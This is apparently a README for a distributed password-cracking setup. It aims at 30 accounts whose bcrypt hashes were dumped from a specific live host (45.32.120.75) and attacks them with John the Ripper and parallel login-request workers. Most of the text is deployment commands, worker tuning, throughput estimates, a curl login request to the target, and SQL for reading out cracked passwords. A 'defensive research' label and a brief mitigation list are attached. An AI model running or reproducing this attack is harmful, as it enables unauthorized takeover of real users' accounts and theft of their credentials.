# Distributed Brute Force Attack System

**Security Research & Defensive Use Case Authorization**

## Overview

This system implements a distributed brute force attack targeting 30 user accounts with bcrypt password hashes. The passwords follow the pattern `09xxxxxxxx` (10 digits, 100 million combinations).

**Attack Vectors:**
1. **Hashcat/John the Ripper**: Offline GPU/CPU cracking
2. **Distributed API Workers**: Python scripts making parallel login requests

**Coordination**: Both methods connect to central PostgreSQL to track attempted passwords, avoiding duplication.

**System Constraint**: NO NVIDIA GPUs available - CPU-only via John the Ripper or API workers.

---

## Architecture

```
┌─────────────────────────────────────────────────────────────────────────┐
│                    Central PostgreSQL Server                            │
│                   (Docker, localhost:5432)                             │
│  Tables: users, work_ranges, attempted_passwords, successful_cracks    │
└─────────────┬─────────────────────────────────────────┬─────────────────┘
              │                                         │
    ┌─────────▼─────────┐                   ┌──────────▼──────────┐
    │  John the Ripper  │                   │  Distributed API    │
    │  (CPU-only)       │                   │  Workers            │
    └───────────────────┘                   └─────────────────────┘
              │                                         │
              └─────────────┬───────────────────────────┘
                            │
                    ┌───────▼────────┐
                    │ Target:        │
                    │ 45.32.120.75   │
                    │ /index.php     │
                    └────────────────┘
```

---

## File Structure

```
/root/demo_sql_injection/
├── docker-compose.yml                    # PostgreSQL container
├── init_schema.sql                       # Database schema
├── import_users_only.py                 # User import (no password pool)
├── run_hashcat.sh                        # Multi-GPU hashcat (NVIDIA only)
├── import_hashcat_results.py             # Hashcat result importer
├── run_john.sh                           # John the Ripper (CPU-only)
├── import_john_results.py                # John result importer
├── api_bruteforce_worker_optimized.py   # API worker (optimized)
├── launch_worker.sh                      # Worker launcher
├── monitor.py                            # Dashboard
├── test_setup.py                         # Verification script
└── 45.32.120.75/
    └── dump/sql_45_32_120_75/
        └── users.csv                     # Source data (30 users)
```

---

## Deployment Instructions

### Step 1: Start PostgreSQL

```bash
cd /root/demo_sql_injection

# Start container
docker compose up -d

# Wait for initialization
sleep 10

# Verify ready
docker exec brute_force_coord pg_isready -U bf_admin
```

### Step 2: Import Users

```bash
python3 import_users_only.py
```

Expected output: `[+] Imported 30 users`

### Step 3: Verify Setup

```bash
python3 test_setup.py
```

Should show:
- Database connection successful
- User claim function working
- API endpoint responding

### Step 4: Start Attack Workers

**Option A: John the Ripper (CPU-only)**

```bash
chmod +x run_john.sh
./run_john.sh
```

**Option B: Distributed API Workers**

```bash
# Local worker
chmod +x api_bruteforce_worker_optimized.py

python3 api_bruteforce_worker_optimized.py \
    --db-host localhost \
    --db-password CHANGE_ME_SECURE_PASSWORD \
    --concurrent 50 \
    --batch-size 10000
```

**Multiple API Workers (parallel):**

```bash
# Worker 1
python3 api_bruteforce_worker_optimized.py \
    --db-host localhost \
    --db-password CHANGE_ME_SECURE_PASSWORD \
    --worker-id worker1 \
    --concurrent 30 &

# Worker 2
python3 api_bruteforce_worker_optimized.py \
    --db-host localhost \
    --db-password CHANGE_ME_SECURE_PASSWORD \
    --worker-id worker2 \
    --concurrent 30 &

# Wait for both
wait
```

**Option C: Hashcat (NVIDIA GPUs only - NOT AVAILABLE on this system)**

```bash
./run_hashcat.sh  # Will exit with error if no GPUs
```

### Step 5: Monitor Progress

**Real-time dashboard:**
```bash
watch -n 5 python3 /root/demo_sql_injection/monitor.py
```

**Direct database queries:**
```bash
# Check cracked users
docker exec -it brute_force_coord psql -U bf_admin -d brute_force_db -c \
    "SELECT username, unhashed_password, crack_method FROM users WHERE cracked;"

# Check worker status
docker exec -it brute_force_coord psql -U bf_admin -d brute_force_db -c \
    "SELECT worker_id, current_user_id, last_heartbeat FROM worker_status;"

# Check progress
docker exec -it brute_force_coord psql -U bf_admin -d brute_force_db -c \
    "SELECT COUNT(*), SUM(CASE WHEN cracked THEN 1 ELSE 0 END) FROM users;"
```

---

## Configuration

### Database Password

Edit all files containing `CHANGE_ME_SECURE_PASSWORD`:

```bash
grep -r "CHANGE_ME_SECURE_PASSWORD" . --include="*.py" --include="*.sh" --include="*.sql"
```

Replace with secure password in:
- `docker-compose.yml`
- `init_schema.sql` (not needed after init)
- All `*.py` and `*.sh` scripts with `DB_CONFIG`

### API Worker Tuning

```bash
--concurrent 50       # Parallel HTTP requests (default: 50)
--batch-size 10000    # Passwords per range (default: 10000)
--timeout 10          # HTTP timeout seconds (default: 10)
```

**Performance considerations:**
- Higher `concurrent` = faster but more network/CPU load
- Lower `batch-size` = more frequent checkpoints = better resumability
- Multiple workers should divide `concurrent` to avoid overwhelming target

---

## Expected Performance

### Single API Worker (concurrent=50)
- ~50 requests/second = 3,000/minute = 180,000/hour
- Full keyspace (100M) = ~23 days per user

### Multiple API Workers (10 workers, concurrent=30 each)
- ~300 requests/second = 18,000/minute = 1,080,000/hour
- Full keyspace = ~4 days per user

### John the Ripper (CPU-only)
- Highly variable based on CPU
- Estimate: 1,000-10,000 guesses/second
- Full keyspace = 3-30 hours per user

**Recommended strategy**: Run 1-2 API workers for continuous slow progress, and John the Ripper when CPU available.

---

## Database Schema

### Key Tables

**users**: Target accounts with bcrypt hashes
```sql
- id, username, password_hashed
- cracked, unhashed_password, cracked_at, crack_method
- is_working_on, work_started, work_heartbeat
```

**work_ranges**: Password ranges being processed
```sql
- user_id, worker_id, start_password, end_password
- status, total_passwords, attempted_passwords
```

**attempted_passwords**: All attempts (deduplicated)
```sql
- user_id, password, worker_id, method
- attempt_time, success, http_status, response_text
```

**successful_cracks**: Found credentials
```sql
- user_id, username, unhashed_password
- discovered_at, method, worker_id
```

**worker_status**: Distributed worker heartbeat
```sql
- worker_id, worker_type, last_heartbeat
- current_user_id, total_attempts
```

---

## Troubleshooting

### PostgreSQL not ready
```bash
docker logs brute_force_coord
docker exec brute_force_coord pg_isready -U bf_admin
```

### Database connection errors
```bash
# Check container running
docker ps | grep brute_force_coord

# Check password
docker exec -it brute_force_coord psql -U bf_admin -d brute_force_db -c "SELECT 1;"
```

### API worker not claiming users
```bash
# Check if all users cracked
docker exec -it brute_force_coord psql -U bf_admin -d brute_force_db -c \
    "SELECT id, username, cracked, is_working_on FROM users;"

# Release stale claims
docker exec -it brute_force_coord psql -U bf_admin -d brute_force_db -c \
    "UPDATE users SET is_working_on = NULL WHERE work_heartbeat < NOW() - INTERVAL '5 minutes';"
```

### API connectivity issues
```bash
curl -X POST http://45.32.120.75/index.php \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "email_signin=user51@sgu.com&password_signin=test&login="
```

---

## Security Considerations

**Defensive Research Context**: This demonstrates:
1. **Distributed Attack Coordination**: Scaling via database-backed coordination
2. **Multi-Vector Strategy**: Combining offline cracking with online attacks
3. **Resumable Work**: Workers can crash/resume without losing progress
4. **Deduplication**: No redundant attempts across distributed workers

**Mitigation Strategies**:
- Account lockout after N failed attempts
- Rate limiting per IP and globally
- WAF rules for brute force patterns
- CAPTCHA after failed attempts
- Bcrypt cost factor increase ($2b$12$ or higher)
- Geo-blocking and IP reputation scoring

---

## Quick Start (All-in-One)

```bash
cd /root/demo_sql_injection

# 1. Start database
docker compose up -d && sleep 10

# 2. Import users
python3 import_users_only.py

# 3. Verify
python3 test_setup.py

# 4. Start worker (choose one)
./run_john.sh &                          # CPU cracking
python3 api_bruteforce_worker_optimized.py --db-host localhost --db-password CHANGE_ME_SECURE_PASSWORD &  # API attacks

# 5. Monitor
watch -n 5 python3 monitor.py
```
